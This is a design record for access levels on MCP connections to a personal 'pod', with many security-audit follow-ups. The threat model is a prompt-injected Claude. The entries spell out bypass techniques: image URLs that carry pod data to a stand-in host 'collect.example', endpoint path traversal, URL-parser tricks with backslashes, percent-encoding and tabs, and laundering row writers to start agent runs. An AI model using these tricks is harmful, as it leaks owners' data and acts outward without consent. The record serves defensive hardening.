# MCP connections have an access level: read, edit or outward

Date: 2026-11-24. Related: [mcp-connector](mcp-connector.md), [connected-apps](connected-apps.md),
[agents-cap-v3](agents-cap-v3.md), [untrusted-tool-content](untrusted-tool-content.md), issues #438, #243, #439.

Every MCP credential ran with the owner's full authority, and the checks before outward actions were ones the model
could pass by itself: `share_publicly` and `publish` confirmed with a review id the model had just been given,
"ask before creating a schedule" was a sentence in a tool description, and rows Claude wrote counted as the owner's,
so Claude copying a filler's text into a queued task row turned it into a run (laundering the #243 origin check).
One prompt injection reaching the owner's Claude (a page, a comment, another MCP server's result, a publication)
could share data publicly, schedule unattended agent runs with repository access, or call write tools.

Considered: a pending-approval queue, where an outward call waits until a device taps Approve (safest per action,
but every outward step needs the phone, and it needs a new inbox flow); and scoped credentials, chosen once per
connection. The owner chose scoped credentials.

Decision:

- **Levels**, ordered: `read` (list, read, describe, preview), `edit` (also change the pod's own layouts,
  components, collections, rows, theme), `outward` (also act outside the pod or irreversibly: share or publish
  publicly, set a handle or calendar feed, schedule, change or link agent runs, add a filler or fetch a file or
  recipe from a new host, call or connect other MCP servers, plug jacks, set collection secrets, watch devices,
  delete a layout, component or collection). `pod_core::mcp::Access`.
- **Stored** on the credential: host.db migration 14 (`mcp_access`) adds `credentials.access` (existing MCP
  credentials get `edit`) and `oauth_codes.access`. A value this build doesn't know is `read`, never more.
- **Chosen** on the OAuth connect page (three choices, `edit` checked), carried by the authorization code to the
  credential; `server pods mcp --access` (default `edit`); the local testing key (`--mcp-key`, never on Fly) is
  `outward`. **Changed** in Settings → Connected apps (`POST /v1/connected-apps/access {id, access}`, layout
  `settings` 0012, existing vocabulary only): the host answers it for the pod's own sessions, so an MCP credential
  can't raise itself; raising to outward asks first.
- **Sent** by the host beside `x-construct-credential: mcp` as `x-construct-mcp-access`, which it strips from every
  incoming request; a pod trusts it only when hosted, and only with that credential (none: `read`). The pod token's
  own session is `outward`.
- **Checked** in `pod_core::mcp` before a tool runs: `list_`, `get_` and `describe_` tools read; the core places its
  own tools and each source its own (`Source::mcp_access`), some by their arguments (a filler in
  `define_collection`/`apply_change`, a `url` in `edit_rows`, the `op` of `agents_schedules`: `list` reads, `pause`
  edits). **Default-deny**: a tool nobody placed needs `outward`. A refusal is a tool error `access_too_low` with
  `needs` and `has`, telling Claude to tell the user. `tools/list` still lists every tool; `initialize` says the
  connection's level. A test pins every tool's level.
- **Provenance**: the call's level is kept in a task-local for the call, so requests its tools make through the
  pod's router see it too. Below `outward`, rows Collections writes for it (`add_row`, `edit_rows`, `run_action`,
  row writes through a layout's action in a preview) record the writer `claude` in `collections_field_writers`, like a
  model's: Agents' origin check refuses to start a run from such a row (the row says Claude wrote it), exports mark
  those values as untrusted, and text an action copies keeps the mark. Agents' reopen action refuses a call below
  `outward`. With `outward`, Claude's writes count as the owner's, as before.

Since then (2026-11-26, security audit): a per-row filler (`url_field`) fetched every row's URL whoever wrote it,
so an `edit` connection could reach any host by writing a row (`add_row`, `edit_rows`, `run_action`) and calling
`collections_refresh`, with the URL carrying what it read from the pod. A URL whose field Claude wrote below
`outward` (writer `claude`) is now fetched only from a host the filler already reaches: one a person's row names,
or one it filled a row from. Other rows wait, and `collections_status` says why. `query_field` searches go to the
pod's own search provider, a host it already reaches, so they are unchanged.

Since then too (the same audit): writers were recorded only for values that changed, so a row Claude brought back
below `outward` (`edit_rows` restore, `undo_edit`, `restore_collection`, a layout's undelete through `run_action`)
kept counting as the owner's: a task the owner had deleted, or marked done, could come back `queued` and start an
agent run. A row Claude brings back is now Claude's whole, every field, though its values are as they were; an
`undo_edit` Claude makes marks every field of the rows it puts back.

Since then too (2026-11-27, security audit): `list_calendar_feeds` gave every connection each feed's URL, and the
URL is a bearer capability: anyone holding it reads the events the feed publishes. A `read` or `edit` connection
could take it out of the pod. Below `outward`, the list now gives each feed without its `url` (name, title,
sources, `updated_at` and the event count stay); `set_calendar_feed` and `rotate_calendar_feed`, which answer a
URL, already needed `outward`.

Since then too (2026-11-28, security audit): a `for_each` agent filler (decision `research-per-row`) made every
link in its request fetchable, the parent row's and the context rows' values included, so an `edit` connection
could add a row (`add_row` on the shopping kit's `shop_needs`, `find_web: true`) whose notes carry a URL holding
what it read, and the research's `web_fetch` sent it. A link in a value Claude wrote below `outward` now stays in
the request as text, but isn't one the research may fetch (`AgentRequest::links_from`, the request without those
values); without the `web_search` jack the API's own fetch reads any link in the conversation, so such a request
gets none. And `use_kit` needs `outward` for a kit that brings fillers (`shopping`), as `define_collection` with
fillers does; `checklist` stays `edit`.

Not done: per-action approval on a device (the other option) and per-tool grants. A connection at `outward` is as
trusted as before this decision, so the owner should give it only to an app they trust with that.

Since then too (2026-12-06, security audit): layout, component and edit-group writes needed only `edit`, and
nothing looked at what the written tree's actions reach, so an `edit` connection (or a scoped grant that applies
edit groups unattended) could plant a button posting `/v1/agents/schedules/create`, `/v1/jacks/plug` or
`/v1/connected-apps/access`, and the owner's tap ran it with the owner's session: the outward action, done for
Claude. Below `outward`, every write of the construct (`construct::write::run_write`: layouts, components, copies,
restores, edit groups, checkpoints, background undo, adoptions) now walks each name it moved, followers re-sealed
over a changed component included, with the adoption check's reach finder (`construct::adopted::outward_reach`:
the element materialized, plus what the inputs it binds make an element it embeds or opens reach), and refuses
with `access_too_low` (`needs: outward`, the `reaches` listed; nothing is written) an outward action that none of
that name's earlier versions (the last 100) reached. Outward here is an agents, jacks or auth endpoint (connected
apps' `access` and `revoke` count as auth, in the adoption classes too), one whose first segment is named only at
the tap, an `action.auth.*` intent, or a dangerous device command (decision `adoption-capabilities`). Deletes and
undo stay `edit`'s, as their tools are. A layout that already has such a button keeps working and can be edited;
restoring a version the owner had is allowed. Agents buttons that only pause are outward by this class too, so
`edit` can't add them; it can still pause through `agents_schedules`.

Since then too (2026-12-12, security audit): that check knew only the core's classes, so an `edit` write could still
add a button acting outside the pod through a source's own actions: `/v1/pixelfed/posts/comment` on a stranger's
post with `$item.<field>` (the owner's data, in public, in the owner's name), `/v1/pixelfed/posts/create`, or
`/v1/taste/sign-in {url, token}` pointing the pod's taste service at another host (a jack's plugging by another
name). A source now names its outward actions (`Source::outward_action`, default none), and the write check counts
them as outward: Pixelfed's comment and create (and an action under `/v1/pixelfed/` named only at the tap), Taste's
sign-in and sign-out (likewise). A like, a bookmark or a Taste reaction only flips a mark the owner sees and can
undo, so screens of posts stay `edit`'s. Adoptions are unchanged: another source's actions already wait for the
adopter's acceptance there.

Since then too (2026-12-13, security audit): the write check reads an endpoint as written, but the engine filled
its `$` bindings at the tap and sent `base URL + endpoint`, which a URL parser resolves: a button an `edit` write
added posting `/v1/collections/$item.c/create`, with `c` a row value it also wrote (`../pixelfed/posts/comment#`),
reached `/v1/pixelfed/posts/comment` (or `../agents/…`, `../jacks/…`) with the owner's session, past every class
above. The engine now refuses an endpoint that doesn't reach the path it names (a `.` or `..` segment, `%2e`
spelled too, a `#` or a control character) before it queues or sends it, as it refuses one off the pod, and so
does the renderer's own send for the web client (`protocol::endpoint_names_its_path`; docs/clients.md, "What the
engine checks itself"). Installed clients older than this fix still resolve them.

Since then too (2026-12-15, security audit): a URL parser also reads `\` in an http(s) path as `/` and strips spaces
at either end, so a value bound at the tap to `..\pixelfed\posts\comment?` passed that check (no segment between
`/`s is `..`) and the web client's `fetch` resolved it to `/v1/pixelfed/posts/comment` (the native engine refused
`\` already). `protocol::endpoint_names_its_path` now refuses a backslash anywhere and a space at either end too.

Since then too (2026-12-13, security audit): "reach new hosts" is outward, but an `edit` write could still name any
site where the pod's screens fetch it: a `core://Image` whose `url` is `https://collect.example/p.png?d=${…}` (or a
literal address holding text Claude read), or a row value a screen draws as a picture. When the owner opened the
screen, the pod's image proxy fetched that address, with the data, and no tap. Scoped grants already refused new
hosts (decision `mcp-grants`); the owner chose the same rule for every connection below `outward`. A construct
write (`construct::write::run_write`, the same walk as the outward-action check) is refused with `access_too_low`
(`reaches` lists each `{element, host}`; nothing is written) when a name it moved now names a web host (any address
in any string, `grant::url_hosts`, on the element materialized) that none of the moved names' earlier versions (the
last 100) named and none of the pod's other live screens names; a host may move between the names one write moved.
Collections refuses the same in its write transaction (`db::new_hosts`): a host in a field Claude wrote (writer
`claude`), or in a definition the call wrote (field defaults, computes), that the row's or definition's earlier
state, the pod's live screens, or a value a person or filler wrote in any row (deleted rows' too) doesn't name.
The cost: below `outward`, Claude can't add a picture or link from a new site (a new shop's product photo, say);
a site the pod already uses is fine, and a filler's fetches are unchanged. Values
written before this fix stay as they are.

Since then too (2026-12-14, security audit): the host check read an address's host only as literal letters after
`http://` or `https://`, but a layout's strings are bound when drawn. A picture `https://${collections://notes/a#site}/p.png?d=${…}`
(or `${…#scheme}://collect.example/…`), with the row holding a bare `collect.example` (or `https`), which names no
address, passed both the layout's and the row's check and sent the data to that site when the owner opened the
screen. `grant::url_hosts` now counts such an address: a host with a binding in it is named by its text as written
(`${collections://notes/a#site}`, new until a screen already uses that same binding there), and an address whose scheme
a binding names by the host after it. Scoped grants' additive check reads hosts the same way.

Since then too (2026-12-16, security audit): `grant::url_hosts` still took the host as the run of host letters
right after `://`, but a URL parser (the native image route's, the image proxy's, a browser's) reads more:
`https:///collect.example/…` and `https://\collect.example/…` (extra slashes and backslashes skipped),
`https://%63ollect.example/…` (percent-decoded), `https://[2001:db8::1]/…`, `https://pics.example。evil.example/…`
(an ideographic full stop is a dot) and a tab or newline inside the host (dropped). Each gave no host, or only a
known one's prefix, and passed. The authority now runs to the `/`, `\`, `?` or `#` that ends it and its host is
the one `reqwest::Url` parses (an authority no parser reads counts as written); in an address that is the whole
string tabs and newlines are dropped as a parser drops them, while one inside a text still ends at the
whitespace and punctuation that end it in prose.

Since then too (2026-12-17, security audit): `grant::url_hosts` looked for addresses only at `://`, but a URL
parser reads a host after `http:` or `https:` without the `//` as well: `https:collect.example/…`,
`https:/collect.example/…` and `https:\collect.example/…` all reach `collect.example`, from a picture's `url` or a
row's value, and passed. Such an address now counts the same. After a binding (`${…}:collect.example/…`) a colon
counts only when a written host or a path follows it, so a time drawn as `${hour}:${minute}` stays plain text.

Since then too (2026-12-18, security audit): the check read each string on its own, so a picture's `url` made only
of bindings (`${a}${b}`, or `h${a}`) named no site, nor did any of the rows it joins (`https:` and
`//collect.example/p.png?d=`), yet drawn it is one address on a new site. An address field (`grant::address_hosts`:
a node's or intent's `url`) built from bindings without `http:` or `https:` written at its start now counts its text
as written as a site, as a bound host does; exactly one binding (`${…}`, `$item.<f>`) is still read where its value
is written. A row value with a `${…}` binding in it is read the same way, since a drawing expands the bindings a
bound value holds. Considered: refusing such addresses in the renderer (needs a client build, and installed clients
would still draw them).

Since then too (2026-12-19, security audit): a `url` of exactly one route value or input (`$route.<f>`, `$in.<f>`)
is read where its value is written, but that is the use site that opens or embeds the layout (`params` on a
`core://Layout` or `action.navigation.open`, `bind` on a reference), and those values were read as text, so
`params: {u: "${a}${b}${c}"}` passed an address built from rows to a picture of `$route.u` past the check. Each
string a use site passes in `params` or `bind` is now read as an address too (`edit_groups::passed_hosts`), and the
pod's other screens count as known only as written: drawn with the inputs the write just bound, a target shows the
very address the write passed it.

Since then too (2026-12-22, security audit): three tools did outward work an `edit` connection could reach through
an argument nobody checked. `apply_change`'s layout edits (`apps`) wrote layouts in Collections' own transaction, past
the construct's write check, so a button acting outward or a picture on a new site was accepted there; they are now
held to that check (`construct::write::no_new_outward`) over everything the call moved, and a refusal undoes the
collection's change with them. A scoped credential's grant must also allow `update_layout` for a call with `apps`
(decision `mcp-grants`). `define_collection` takes one `filler` as well as `fillers`, and only the second was
outward; both are. And `restore_collection_version` to a version whose fillers aren't the current ones starts them,
so it needs `outward` too; other versions stay `edit`'s.

Since then too (2026-12-22, the same audit): the pod itself writes rows of one collection for a write to another, and
those kept no writer, so they counted as the owner's. A lookup with `learn: true` puts a rule into the collection it
reads and a snapshot a daily copy into `into`; an `edit` connection could point either at the linked tasks
collection and have its own words `queued` there, starting an agent run, and a page's text a filler wrote lost its
mark on the way. A learned rule's value now keeps the writer of the write that taught it (a model's answer: `model`)
and its key the writer of the input; a rule made from answers cached before is `derived`, since the cache doesn't
say whose they were. A snapshot's copy keeps its value's writer, else is `derived`, as a lookup's copy is, so a
row a snapshot made starts no run until a person sets it. And what a definition change below outward computes for
the rows already there is Claude's. Rows written before this keep what they had.

Since then too (2026-12-23, security audit): `stage_edit_group` rolls its writes back and answers no moved names,
so the write check saw nothing, and the owner's Apply (`POST /v1/edit-groups/apply`, from Settings or any button
that calls it) makes the group live with the owner's access, unchecked. An `edit` connection could stage a button
acting outward, or a picture that sends pod data to a new site, that `update_layout` refuses. Below `outward`,
staging now runs the same check (`construct::write::no_new_outward`) over everything the group moves, before the
rollback, and refuses the group. Considered: checking at Apply instead (the pod would refuse the owner's own tap, and
a group doesn't say who staged it). Groups staged before this stay as they are.

Since then too (2026-12-24, security audit): the renderer no longer expands the bindings a bound value holds
(`Ctx::text_with` reads the expression as written once, and draws each value as it is). A stranger's display name, a
page's text or a preview's injected entity could name another entity of the drawing and have it drawn or sent in a
picture's address, or name its own field, which never ended: the app hung, and on the pod a drawing kept its turn
until a restart. The row check still counts a value with a `${…}` as an address, since installed clients expand it
until they are updated.

Since then too (2026-12-25, security audit): what a layout binds was followed one edge deep, and only its plain texts
were read as addresses. Home could bind an outward action to a layout that only passes its input on to the one that
draws the button, or a list of picture addresses to a layout that draws one per entry, and neither was seen. The
write check now draws every element the inputs of a moved name are passed on to, however many layouts pass them
(`construct::adopted::Walk`), and reads both the outward actions and the sites there. What an element reaches by itself,
through what it binds itself too, is still its own write's; a write whose inputs reach more than 500 element
instances is refused.

Since then too (2026-12-27, security audit): a definition writes into rows too, and nobody asked whose it was. With
`apply_change`, an `edit` connection could give the linked tasks collection's `notes` a default of its own words and
`status` the default `queued` (or an expression, or an action with those literals), and the owner's next task, which
counts as the owner's, started an agent run with them. A definition now keeps who set each field's default, each
field's compute and each action (`model::Definition::sign`, on every write of a definition: what a call below
`outward` changes is Claude's, what a person or an `outward` call changes is theirs, the rest keeps its mark;
restoring an older version is such a write too). A value a row reads from Claude's default, what Claude's expression or model prompt
computes and what an action of Claude's writes as a literal count as Claude's (`db::writer_of`), whoever wrote the
row, so they start no run and exports mark them. What the owner writes over a default is the owner's; a field Claude
computes stays Claude's until its compute is changed with `outward` access. Considered: refusing such changes below
`outward` on the linked collection only, which would need Collections to ask Agents, would miss a value copied there
from another collection, and would stop harmless edits. Definitions changed before this keep no mark.

Since then too (2026-12-28, security audit): a URL parser drops tabs and newlines anywhere in an address, but
`grant::url_hosts` dropped them only from the host on, so a picture's or a row's `ht<TAB>tps://collect.example/…`, with
what Claude read written out in it, named no site and passed. A string that starts with `http:` or `https:` once its tabs
and newlines are gone now counts as that address too. Text with an address on a line of its own reads as before.

Since then too (2026-12-29, security audit): whose a computed value is reads from the definition, which kept no trace
once its compute was gone. An `edit` connection could give `notes` an expression of its own words, let the owner add a
task, take the compute away (or restore a version without it), and the text left in the row counted as the owner's: it
started an agent run once the owner queued the task. A lookup's or a model's values became the owner's the same way,
at any access. When a definition change removes or changes a field's compute, each value it leaves in a row now keeps
its writer as a record (`compute::keep_writers`). A field that a person's or an `outward` call's change computes again
drops the old record, so it is read from the new compute.

Since then too (2026-12-31, security audit): an action settles the computes that follow its writes inside its own
transaction, which forgets the rows it changed, and only then was the call's write looked at. So `run_action` below
`outward` could write a picture's address on a new site, which `add_row` and `edit_rows` refuse, and a grant that allows
`run_action` (decision [mcp-grants](mcp-grants.md)) didn't hold for the rows an action wrote or deleted. An action now
asks both checks (`refused_writes`) before it settles; a journey walk's dry run, which writes nothing, isn't asked, as
before.

Since then too (2027-01-02, security audit): the check knew an endpoint named only at the tap by a `$` in its first
segment after `/v1/`, so `/$item.p` (or `/${…}`), whose first segment is empty, passed, and a device command was compared
as written, so `$item.c` passed too. A layout with either is refused when it is saved, but a component's update
re-seals the layouts that use it without that check, so an `edit` connection could put such a button on a screen
and a row holding `v1/agents/schedules/create` (or `leave_pod`) made the owner's tap run it. Below `outward`, an
endpoint that isn't `/v1/` and a first segment written out, and a command that isn't a plain word, now count as
outward. Adoption refuses a command named only at the tap (decision
[adoption-capabilities](adoption-capabilities.md)), as it refuses such an endpoint. Considered: checking the re-sealed
layouts as saved ones are, which would refuse a component's fix because of an older fault in some layout.
